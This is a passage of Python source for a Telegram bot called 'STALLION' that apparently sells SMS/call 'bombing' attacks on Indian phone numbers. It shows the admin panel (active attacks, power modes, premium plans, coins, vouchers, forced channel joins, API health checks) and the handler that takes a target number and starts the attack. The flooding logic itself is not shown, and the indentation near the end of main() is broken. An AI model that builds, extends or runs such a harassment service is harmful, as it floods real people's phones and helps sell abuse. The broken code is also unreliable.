                f"• <b>Last Status:</b> {hosting._state['last_msg']}\n"
                "━━━━━━━━━━━━━━━━━━━━"
            )
            await query.edit_message_text(
                text,
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")]]),
                parse_mode="HTML",
            )

        elif data == "adm_active_attacks":
            snap = bomber.get_active_attacks_snapshot()
            if not snap:
                await query.edit_message_text(
                    "🚀 <b>ACTIVE ATTACKS</b>\n\n✅ No attacks currently running.",
                    reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")]]),
                    parse_mode="HTML",
                )
                return
            lines = ["🚀 <b>ACTIVE ATTACKS</b>", "━━━━━━━━━━━━━━━━━━━━"]
            rows = []
            for a in snap:
                lines.append(
                    f"• uid:<code>{a['user_id']}</code> @{a['username'] or '—'} → +91 <code>{a['phone']}</code>\n"
                    f"  ├ Started: {a['started_at']}\n"
                    f"  ├ Elapsed: {a['elapsed']}s / {a['duration']*60}s\n"
                    f"  ├ Remaining: {a['remaining']}s\n"
                    f"  └ ✅{a['success']} ❌{a['failed']} | ⚡{a['power']}%"
                )
                rows.append([InlineKeyboardButton(
                    f"🛑 Stop uid:{a['user_id']} → +91{a['phone']}",
                    callback_data=f"stop_atk_{a['user_id']}",
                )])
            rows.append([InlineKeyboardButton("🔄 Refresh", callback_data="adm_active_attacks")])
            rows.append([InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")])
            await query.edit_message_text("\n".join(lines), reply_markup=InlineKeyboardMarkup(rows), parse_mode="HTML")

        elif data == "adm_banned_list":
            banned = bomber.db.get_banned_users()
            if not banned:
                await query.edit_message_text(
                    "🚫 <b>BANNED USERS</b>\n\n✅ Nobody is banned.",
                    reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")]]),
                    parse_mode="HTML",
                )
                return
            lines = ["🚫 <b>BANNED USERS</b>", "━━━━━━━━━━━━━━━━━━━━"]
            rows = []
            for u in banned:
                lines.append(f"• uid:<code>{u['user_id']}</code> @{u['username'] or '—'} ({u['first_name'] or ''})")
                rows.append([InlineKeyboardButton(
                    f"✅ Unban {u['user_id']}",
                    callback_data=f"unban_uid_{u['user_id']}",
                )])
            rows.append([InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")])
            await query.edit_message_text("\n".join(lines), reply_markup=InlineKeyboardMarkup(rows), parse_mode="HTML")

        elif data.startswith("unban_uid_"):
            tid = int(data.replace("unban_uid_", ""))
            bomber.db.set_ban_status(tid, False)
            await handle_admin_callback(query, context, "adm_banned_list", user_id)

        elif data == "adm_premium_list":
            prem = bomber.db.get_premium_users()
            if not prem:
                await query.edit_message_text(
                    "💎 <b>PREMIUM USERS</b>\n\n✅ Nobody is premium.",
                    reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")]]),
                    parse_mode="HTML",
                )
                return
            lines = ["💎 <b>PREMIUM USERS</b>", "━━━━━━━━━━━━━━━━━━━━"]
            rows = []
            for u in prem:
                exp = u["premium_expiry"] or "—"
                lines.append(f"• uid:<code>{u['user_id']}</code> @{u['username'] or '—'} → {exp}")
                rows.append([InlineKeyboardButton(
                    f"🗑 Revoke {u['user_id']}",
                    callback_data=f"revoke_uid_{u['user_id']}",
                )])
            rows.append([InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")])
            await query.edit_message_text("\n".join(lines), reply_markup=InlineKeyboardMarkup(rows), parse_mode="HTML")

        elif data.startswith("revoke_uid_"):
            tid = int(data.replace("revoke_uid_", ""))
            bomber.db.revoke_premium(tid)
            await handle_admin_callback(query, context, "adm_premium_list", user_id)

        elif data == "adm_power_menu":
            rows = [
                [InlineKeyboardButton("⚙️ Set Power Modes for User", callback_data="adm_set_power")],
                [InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")],
            ]
            text = (
                "⚡ <b>POWER MODES MANAGEMENT</b>\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                "Configure which power multipliers each premium user can select.\n\n"
                "• <b>100%</b> — Always available\n"
                "• <b>200%</b> — Can be granted\n"
                "• <b>300%</b> — Can be granted\n"
                "• <b>MAX</b> — Owner-only (automatic)\n\n"
                "Tap 'Set Power Modes' and send:\n"
                "<code>&lt;user_id&gt; &lt;mode1,mode2&gt;</code>\n"
                "Example: <code>123456789 100,200,300</code>"
            )
            await query.edit_message_text(text, reply_markup=InlineKeyboardMarkup(rows), parse_mode="HTML")

        elif data == "adm_set_power":
            bomber.user_states[user_id] = {"step": "admin_set_power"}
            await query.edit_message_text(
                "⚡ <b>SET POWER MODES</b>\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                "Send: <code>&lt;user_id&gt; &lt;mode1,mode2,...&gt;</code>\n\n"
                "Example: <code>123456789 100,200,300</code>\n"
                "Modes available: 100, 200, 300",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Power Menu", callback_data="adm_power_menu")]]),
                parse_mode="HTML",
            )

        elif data == "adm_protect_menu":
            protected = bomber.db.get_protected_numbers()
            listing = ", ".join(f"<code>{r['phone']}</code>" for r in protected[:15]) or "None"
            bomber.user_states[user_id] = {"step": "admin_toggle_protect"}
            await query.edit_message_text(
                "🛡 <b>NUMBER PROTECTION</b>\n"
                f"Protected: {listing}\n\n"
                "Send a <b>10-digit number</b> to toggle protection:",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")]]),
                parse_mode="HTML",
            )

        elif data == "adm_vip_menu":
            bomber.user_states[user_id] = {"step": "admin_vip_action"}
            await query.edit_message_text(
                "💎 <b>GRANT / REVOKE PREMIUM</b>\n"
                "Send: <code>&lt;user_id&gt; &lt;days&gt;</code> to grant/extend\n"
                "Or send: <code>revoke &lt;user_id&gt;</code> to remove access.",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")]]),
                parse_mode="HTML",
            )

        elif data == "adm_ban_menu":
            bomber.user_states[user_id] = {"step": "admin_ban_action"}
            await query.edit_message_text(
                "🔨 <b>BAN / UNBAN USER</b>\n"
                "Send: <code>ban &lt;user_id&gt;</code> or <code>unban &lt;user_id&gt;</code>",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")]]),
                parse_mode="HTML",
            )

        elif data == "adm_channels_menu":
            chs = bomber.db.get_force_channels()
            ch_lines = []
            for c in chs:
                kind = "📢 Channel" if str(c["chat_id"]).startswith("-100") else "👥 Group/Channel"
                ch_lines.append(f"• {kind} <b>{c['title']}</b> (<code>{c['chat_id']}</code>)")
            if not ch_lines:
                ch_lines = ["None configured."]
            bomber.user_states[user_id] = {"step": "admin_channel_action"}
            await query.edit_message_text(
                "📢 <b>FORCE JOIN CHANNELS / GROUPS</b>\n"
                + "\n".join(ch_lines)
                + "\n\nSend:\n"
                "<code>add @channel</code> or <code>add -100xxxxxxxxx</code>\n"
                "<code>remove @channel</code> or <code>remove -100xxxxxxxxx</code>\n\n"
                "💡 Groups can be added using their numeric ID (e.g., <code>-1001234567890</code>)",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")]]),
                parse_mode="HTML",
            )

        elif data == "adm_broadcast":
            bomber.user_states[user_id] = {"step": "admin_broadcast_text"}
            await query.edit_message_text(
                "📣 <b>BROADCAST MESSAGE</b>\nSend the message text you want to broadcast to all active users:",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")]]),
                parse_mode="HTML",
            )

        elif data == "adm_vouchers":
            vouchers = bomber.db.list_vouchers()
            active = sum(1 for v in vouchers if int(v["uses_left"] or 0) > 0)
            text = (
                "🎟 <b>VOUCHER MANAGER</b>\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                f"Total Vouchers: <b>{len(vouchers)}</b>\n"
                f"Active (uses left): <b>{active}</b>\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                "Generate voucher codes that users redeem for coins."
            )
            rows = [
                [InlineKeyboardButton("➕ Generate Voucher", callback_data="adm_gen_voucher")],
                [InlineKeyboardButton("📋 List All Vouchers", callback_data="adm_list_vouchers")],
                [InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")],
            ]
            await query.edit_message_text(text, reply_markup=InlineKeyboardMarkup(rows), parse_mode="HTML")

        elif data == "adm_gen_voucher":
            bomber.user_states[user_id] = {"step": "admin_gen_voucher"}
            await query.edit_message_text(
                "➕ <b>GENERATE VOUCHER</b>\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                "Send: <code>coins uses [days]</code>\n\n"
                "<b>Examples:</b>\n"
                "<code>100 5 7</code> → 100 coins, 5 uses, expires in 7 days\n"
                "<code>50 1</code> → 50 coins, single use, no expiry",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Vouchers", callback_data="adm_vouchers")]]),
                parse_mode="HTML",
            )

        elif data == "adm_list_vouchers":
            vouchers = bomber.db.list_vouchers()
            if not vouchers:
                text = "📋 <b>NO VOUCHERS</b>\n\nGenerate one with 'Generate Voucher'."
            else:
                lines = ["📋 <b>ALL VOUCHERS</b>", "━━━━━━━━━━━━━━━━━━━━"]
                for v in vouchers[:20]:
                    exp = "Never"
                    if v["expiry_date"]:
                        try:
                            exp_dt = datetime.fromisoformat(v["expiry_date"])
                            exp = exp_dt.strftime("%Y-%m-%d")
                        except Exception:
                            pass
                    status = "✅" if int(v["uses_left"] or 0) > 0 else "❌"
                    lines.append(
                        f"{status} <code>{v['code']}</code> | {v['coins']}c | {v['uses_left']} uses | exp: {exp}"
                    )
                if len(vouchers) > 20:
                    lines.append(f"\n<i>... and {len(vouchers) - 20} more</i>")
                text = "\n".join(lines)
            await query.edit_message_text(
                text,
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Vouchers", callback_data="adm_vouchers")]]),
                parse_mode="HTML",
            )

        elif data == "adm_give_coins":
            bomber.user_states[user_id] = {"step": "admin_give_coins"}
            await query.edit_message_text(
                "🪙 <b>GIVE COINS</b>\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                "Send: <code>&lt;user_id&gt; &lt;amount&gt;</code>\n"
                "Example: <code>123456789 50</code>",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")]]),
                parse_mode="HTML",
            )

        elif data == "adm_prices":
            lines = ["💰 <b>PURCHASE PRICES</b>", "━━━━━━━━━━━━━━━━━━━━"]
            for key, pkg in PURCHASE_CATALOG.items():
                lines.append(f"• <code>{key}</code> — {pkg['name']} → <b>{bomber.db.get_price(key)}</b>")
            lines.extend([
                "",
                "Tap 'Set Price' to update any price.",
                "Send: <code>&lt;key&gt; &lt;new_price&gt;</code>",
                "Example: <code>pkg_10 ₹75</code>",
            ])
            rows = [
                [InlineKeyboardButton("✏️ Set Price", callback_data="adm_set_price")],
                [InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")],
            ]
            await query.edit_message_text("\n".join(lines), reply_markup=InlineKeyboardMarkup(rows), parse_mode="HTML")

        elif data == "adm_set_price":
            bomber.user_states[user_id] = {"step": "admin_set_price"}
            keys = ", ".join(PURCHASE_CATALOG.keys())
            await query.edit_message_text(
                "✏️ <b>SET PRICE</b>\n"
                "━━━━━━━━━━━━━━━━━━━━\n"
                "Send: <code>&lt;item_key&gt; &lt;new_price&gt;</code>\n\n"
                f"Available keys: <code>{keys}</code>\n\n"
                "Example: <code>pkg_10 ₹75</code>",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Prices", callback_data="adm_prices")]]),
                parse_mode="HTML",
            )

        elif data == "adm_check_apis":
            if not ALL_APIS:
                await query.edit_message_text(
                    "❌ No APIs configured.",
                    reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")]]),
                )
                return
            await query.edit_message_text(
                f"🔍 Testing {len(ALL_APIS)} APIs... Please wait.\nThe result will be sent as a .txt file.",
                parse_mode="HTML",
            )
            working, broken = await bomber.check_apis()
            txt_lines = [
                "=" * 72, "API HEALTH CHECK REPORT",
                f"Generated : {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}",
                f"Total     : {len(ALL_APIS)}",
                f"Working   : {len(working)}",
                f"Broken    : {len(broken)}",
                "=" * 72, "", "", "[ ✅ WORKING APIs ]",
            ]
            if not working:
                txt_lines.append("  (none)")
            for w in working:
                txt_lines.append(f"  ✓ {w['name']:40s} | status:{w['status']}")
            txt_lines.append("\n\n[ ❌ BROKEN APIs ]")
            if not broken:
                txt_lines.append("  (none)")
            for b in broken:
                txt_lines.append(f"  ✗ {b['name']:40s} | status:{b['status']} | error:{b['error']}")
            txt = "\n".join(txt_lines)
            bio = io.BytesIO(txt.encode("utf-8"))
            bio.name = f"api_check_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
            await context.bot.send_document(
                chat_id=user_id, document=bio,
                caption=f"✅ Working: {len(working)} | ❌ Broken: {len(broken)} | Total: {len(ALL_APIS)}",
            )

        elif data == "adm_maintenance":
            current = "ON" if bomber.db.is_maintenance() else "OFF"
            rows = [
                [InlineKeyboardButton("🛠 Turn ON", callback_data="maint_on")],
                [InlineKeyboardButton("✅ Turn OFF", callback_data="maint_off")],
                [InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")],
            ]
            await query.edit_message_text(
                f"🛠 <b>MAINTENANCE MODE</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"Current status: <b>{current}</b>\n\n"
                f"• When ON: non-admin users are blocked.\n"
                f"• When OFF: users are notified the bot is back online.",
                reply_markup=InlineKeyboardMarkup(rows),
                parse_mode="HTML",
            )

        elif data == "maint_on":
            bomber.db.set_maintenance(True)
            await query.edit_message_text(
                "🛠 <b>Maintenance Mode ENABLED</b>\n\nNon-admin users are now blocked from the bot.",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Maintenance", callback_data="adm_maintenance")]]),
                parse_mode="HTML",
            )

        elif data == "maint_off":
            bomber.db.set_maintenance(False)
            await query.edit_message_text(
                "✅ <b>Maintenance Mode DISABLED</b>\n\nBroadcasting 'Bot is back online' to all users...",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Maintenance", callback_data="adm_maintenance")]]),
                parse_mode="HTML",
            )
            await broadcast_back_online(context.bot)

        elif data == "adm_export_db":
            await query.edit_message_text("📥 Generating DB export...")
            txt = bomber.db.export_to_text()
            bio = io.BytesIO(txt.encode("utf-8"))
            bio.name = f"stallion_db_export_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
            await context.bot.send_document(chat_id=user_id, document=bio, caption="📄 Full database export")
            await context.bot.send_message(
                chat_id=user_id,
                text="✅ Export sent. Use the button below to return to admin panel.",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")]]),
            )

    except Exception as e:
        logger.exception("Admin callback error for data=%s", data)
        try:
            await query.edit_message_text(
                f"❌ Error processing: <code>{e}</code>",
                reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("⬅️ Admin Panel", callback_data="admin_panel")]]),
                parse_mode="HTML",
            )
        except Exception:
            pass


# ==========================================
# 💬 TEXT MESSAGE HANDLER
# ==========================================
async def handle_message(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not update.message or not update.message.text:
        return

    user = update.effective_user
    user_id = user.id
    text = update.message.text.strip()

    bomber.db.add_user(user_id, user.username, user.first_name)

    if not await ensure_user_allowed(update, context):
        return

    # Reply keyboard shortcuts
    if text == "🚀 Launch Attack":
        await show_attack_menu(update, context)
        return
    if text == "🛑 Stop Attack":
        await stop_command(update, context)
        return
    if text == "💎 Premium Plans":
        await show_premium_menu(update, context)
        return
    if text == "💼 Wallet & Coins":
        await show_wallet_menu(update, context)
        return
    if text == "👤 Account & Referrals":
        await show_account_info(update, context)
        return
    if text == "🛠 Admin Panel" and bomber.is_admin(user_id):
        await open_admin_panel(update, context)
        return

    state = bomber.user_states.get(user_id)
    if not state:
        return

    step = state.get("step")

    if step == "awaiting_custom_duration":
        if not text.isdigit():
            await update.message.reply_text(f"❌ Enter a valid number between 1 and {PREMIUM_DURATION}.")
            return
        mins = int(text)
        if mins < 1 or mins > PREMIUM_DURATION:
            await update.message.reply_text(f"❌ Duration must be between 1 and {PREMIUM_DURATION} minutes.")
            return
        bomber.user_states[user_id] = {"step": "awaiting_power", "duration": mins}
        await show_power_menu(update, context, mins)
        return

    if step == "awaiting_phone":
        if not text.isdigit() or len(text) != 10:
            await update.message.reply_text("❌ Please send a valid <b>10-digit</b> Indian mobile number.", parse_mode="HTML")
            return
        duration = state.get("duration", NORMAL_DURATION)
        power = state.get("power", "100")
        bomber.user_states.pop(user_id, None)
        result_msg = await bomber.start_bombing(user_id, text, duration, power)
        await update.message.reply_text(result_msg, parse_mode="HTML")
        return

    if step == "awaiting_voucher_code":
        bomber.user_states.pop(user_id, None)
        code = text.strip().upper()
        result = bomber.db.redeem_voucher(code, user_id)
        if "error" in result:
            error_msgs = {
                "not_found": "❌ Voucher code not found. Check the code and try again.",
                "expired": "❌ This voucher has expired.",
                "used_up": "❌ This voucher has been fully used up.",
                "already_redeemed": "❌ You've already redeemed this voucher.",
            }
            await update.message.reply_text(error_msgs.get(result["error"], "❌ Invalid voucher."))
            return
        new_bal = bomber.db.get_coins(user_id)
        await update.message.reply_text(
            f"✅ <b>Voucher Redeemed!</b>\n"
            f"━━━━━━━━━━━━━━━━━━━━\n"
            f"🎟 Code: <code>{code}</code>\n"
            f"🪙 Added: <b>+{result['coins']} coins</b>\n"
            f"💰 New Balance: <b>{new_bal} coins</b>",
            parse_mode="HTML",
        )
        return

    # ===== ADMIN TEXT STATES =====
    if bomber.is_admin(user_id):
        if step == "admin_toggle_protect":
            if not text.isdigit() or len(text) != 10:
                await update.message.reply_text("❌ Send a valid 10-digit number.")
                return
            bomber.user_states.pop(user_id, None)
            if bomber.db.is_number_protected(text):
                bomber.db.unprotect_number(text, user_id)
                await update.message.reply_text(f"🔓 Unprotected <code>+91 {text}</code>.", parse_mode="HTML")
            else:
                bomber.db.protect_number(text, user_id)
                await update.message.reply_text(f"🛡 Protected <code>+91 {text}</code>.", parse_mode="HTML")
            return

        if step == "admin_vip_action":
            parts = text.split()
            bomber.user_states.pop(user_id, None)
            if len(parts) == 2 and parts[0].lower() == "revoke" and parts[1].isdigit():
                tid = int(parts[1])
                bomber.db.revoke_premium(tid)
                await update.message.reply_text(f"🗑 Revoked Premium from <code>{tid}</code>.", parse_mode="HTML")
            elif len(parts) == 2 and parts[0].isdigit() and parts[1].isdigit():
                tid, days = int(parts[0]), int(parts[1])
                exp = bomber.db.set_premium_days(tid, days, extend=True)
                await update.message.reply_text(
                    f"💎 Granted <b>{days} days</b> to <code>{tid}</code> (until {exp.strftime('%Y-%m-%d %H:%M')}).",
                    parse_mode="HTML",
                )
            else:
                await update.message.reply_text(
                    "❌ Invalid format. Use <code>&lt;user_id&gt; &lt;days&gt;</code> or <code>revoke &lt;user_id&gt;</code>.",
                    parse_mode="HTML",
                )
            return

        if step == "admin_ban_action":
            parts = text.split()
            bomber.user_states.pop(user_id, None)
            if len(parts) == 2 and parts[1].isdigit():
                action, tid = parts[0].lower(), int(parts[1])
                if action == "ban" and tid != ADMIN_ID:
                    bomber.db.set_ban_status(tid, True)
                    await update.message.reply_text(f"🔨 Banned user <code>{tid}</code>.", parse_mode="HTML")
                elif action == "unban":
                    bomber.db.set_ban_status(tid, False)
                    await update.message.reply_text(f"✅ Unbanned user <code>{tid}</code>.", parse_mode="HTML")
                else:
                    await update.message.reply_text(
                        "❌ Invalid action. Use <code>ban &lt;user_id&gt;</code> or <code>unban &lt;user_id&gt;</code>.",
                        parse_mode="HTML",
                    )
            else:
                await update.message.reply_text(
                    "❌ Invalid format. Use <code>ban &lt;user_id&gt;</code> or <code>unban &lt;user_id&gt;</code>.",
                    parse_mode="HTML",
                )
            return

        if step == "admin_channel_action":
            parts = text.split()
            bomber.user_states.pop(user_id, None)
            if len(parts) < 2:
                await update.message.reply_text(
                    "❌ Use <code>add &lt;channel&gt;</code> or <code>remove &lt;channel&gt;</code>.",
                    parse_mode="HTML",
                )
                return
            action = parts[0].lower()
            chat_id = parts[1].strip()
            if action == "add":
                invite_link = parts[2] if len(parts) > 2 else ""
                title = chat_id
                try:
                    lookup = int(chat_id) if chat_id.lstrip("-").isdigit() else chat_id
                    chat_obj = await context.bot.get_chat(lookup)
                    title = chat_obj.title or chat_id
                    if not invite_link and getattr(chat_obj, "username", None):
                        invite_link = f"https://t.me/{chat_obj.username}"
                except Exception:
                    pass
                bomber.db.add_force_channel(chat_id, title=title, invite_link=invite_link)
                await update.message.reply_text(f"📢 Added force-join: <b>{title}</b> (<code>{chat_id}</code>)", parse_mode="HTML")
            elif action == "remove":
                if bomber.db.remove_force_channel(chat_id):
                    await update.message.reply_text(f"🗑 Removed force-join <code>{chat_id}</code>.", parse_mode="HTML")
                else:
                    await update.message.reply_text("ℹ️ Channel not found in force-join list.")
            else:
                await update.message.reply_text("❌ Unknown action. Use <code>add</code> or <code>remove</code>.", parse_mode="HTML")
            return

        if step == "admin_broadcast_text":
            bomber.user_states.pop(user_id, None)
            user_ids = bomber.db.get_all_user_ids()
            sent, failed = 0, 0
            for uid in user_ids:
                try:
                    await context.bot.send_message(chat_id=uid, text=text, parse_mode="HTML")
                    sent += 1
                    await asyncio.sleep(0.05)
                except Exception:
                    failed += 1
            await update.message.reply_text(
                f"📣 <b>Broadcast complete</b>\n✅ Sent: {sent}\n❌ Failed: {failed}",
                parse_mode="HTML",
            )
            return

        if step == "admin_gen_voucher":
            parts = text.split()
            bomber.user_states.pop(user_id, None)
            if len(parts) < 2 or not parts[0].isdigit() or not parts[1].isdigit():
                await update.message.reply_text("❌ Use <code>coins uses [days]</code>.", parse_mode="HTML")
                return
            coins = int(parts[0])
            uses = int(parts[1])
            days = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else None
            if coins < 1 or uses < 1:
                await update.message.reply_text("❌ Coins and uses must be positive.")
                return
            expiry = (datetime.now() + timedelta(days=days)).isoformat() if days else None
            code = bomber.db.create_voucher(coins, uses, expiry, user_id)
            if not code:
                await update.message.reply_text("❌ Failed to generate voucher code.")
                return
            exp_str = f"{days} days" if days else "Never"
            await update.message.reply_text(
                f"✅ <b>Voucher Created</b>\n"
                f"🎟 <code>{code}</code>\n"
                f"🪙 {coins} coins | {uses} uses | expires: {exp_str}",
                parse_mode="HTML",
            )
            return

        if step == "admin_give_coins":
            parts = text.split()
            bomber.user_states.pop(user_id, None)
            if len(parts) != 2 or not parts[0].isdigit() or not parts[1].isdigit():
                await update.message.reply_text("❌ Use <code>&lt;user_id&gt; &lt;amount&gt;</code>.", parse_mode="HTML")
                return
            tid, amount = int(parts[0]), int(parts[1])
            if amount < 1:
                await update.message.reply_text("❌ Amount must be positive.")
                return
            new_bal = bomber.db.add_coins(tid, amount, "coin_add")
            await update.message.reply_text(
                f"🪙 Gave <b>{amount} coins</b> to <code>{tid}</code>. New balance: <b>{new_bal}</b>.",
                parse_mode="HTML",
            )
            return

        if step == "admin_set_price":
            parts = text.split(None, 1)
            bomber.user_states.pop(user_id, None)
            if len(parts) < 2:
                await update.message.reply_text("❌ Use <code>&lt;key&gt; &lt;price&gt;</code>.", parse_mode="HTML")
                return
            key = parts[0].strip()
            price = parts[1].strip()
            if key not in PURCHASE_CATALOG:
                await update.message.reply_text(f"❌ Unknown key. Valid: {', '.join(PURCHASE_CATALOG.keys())}")
                return
            bomber.db.set_price(key, price)
            await update.message.reply_text(
                f"✅ Price for <b>{PURCHASE_CATALOG[key]['name']}</b> set to <b>{price}</b>.",
                parse_mode="HTML",
            )
            return

        if step == "admin_set_power":
            parts = text.split()
            bomber.user_states.pop(user_id, None)
            if len(parts) < 2 or not parts[0].isdigit():
                await update.message.reply_text("❌ Use <code>&lt;user_id&gt; &lt;modes&gt;</code>.", parse_mode="HTML")
                return
            tid = int(parts[0])
            modes = [m.strip() for m in parts[1].split(",") if m.strip()]
            bomber.db.set_allowed_power_modes(tid, modes)
            final_modes = bomber.db.get_allowed_power_modes(tid)
            await update.message.reply_text(
                f"✅ Power modes for <code>{tid}</code>: <b>{', '.join(final_modes)}</b>.",
                parse_mode="HTML",
            )
            return


# ==========================================
# 🚀 ENTRY POINT
# ==========================================
def main():
    app = Application.builder().token(BOT_TOKEN).build()

    # Commands
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("stop", stop_command))
    app.add_handler(CommandHandler("ping", ping_cmd))
    app.add_handler(CommandHandler("redeem", redeem_cmd))
    app.add_handler(CommandHandler("wallet", wallet_cmd))
    app.add_handler(CommandHandler("backup", backup_cmd))
    app.add_handler(CommandHandler("dbinfo", dbinfo_cmd))
    app.add_handler(CommandHandler("protect", protect_cmd))
    app.add_handler(CommandHandler("unprotect", unprotect_cmd))
    app.add_handler(CommandHandler("protected", protected_list_cmd))
    app.add_handler(CommandHandler("grant", grant_vip_cmd))
    app.add_handler(CommandHandler("revoke", revoke_vip_cmd))
    app.add_handler(CommandHandler("ban", ban_cmd))
    app.add_handler(CommandHandler("unban", unban_cmd))
    app.add_handler(CommandHandler("addchannel", add_channel_cmd))
    app.add_handler(CommandHandler("remchannel", remove_channel_cmd))
    app.add_handler(CommandHandler("logs", logs_cmd))
    app.add_handler(CommandHandler("genvoucher", gen_voucher_cmd))
    app.add_handler(CommandHandler("delvoucher", del_voucher_cmd))
    app.add_handler(CommandHandler("givecoins", give_coins_cmd))
    app.add_handler(CommandHandler("activeattacks", active_attacks_cmd))
    app.add_handler(CommandHandler("maintenance", maintenance_cmd))
    app.add_handler(CommandHandler("setprice", set_price_cmd))
    app.add_handler(CommandHandler("setpower", set_power_cmd))
    app.add_handler(CommandHandler("checkapis", check_apis_cmd))
    app.add_handler(CommandHandler("exportdb", export_db_cmd))

    # Callback router
    app.add_handler(CallbackQueryHandler(handle_callback))

    # Text messages (must be last)
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_message))

        logger.info("🚀 STALLION bot starting...")
        try:
        asyncio.get_running_loop()
    except RuntimeError:
        asyncio.set_event_loop(asyncio.new_event_loop())
    app.run_polling(allowed_updates=Update.ALL_TYPES)



if __name__ == "__main__":
    main()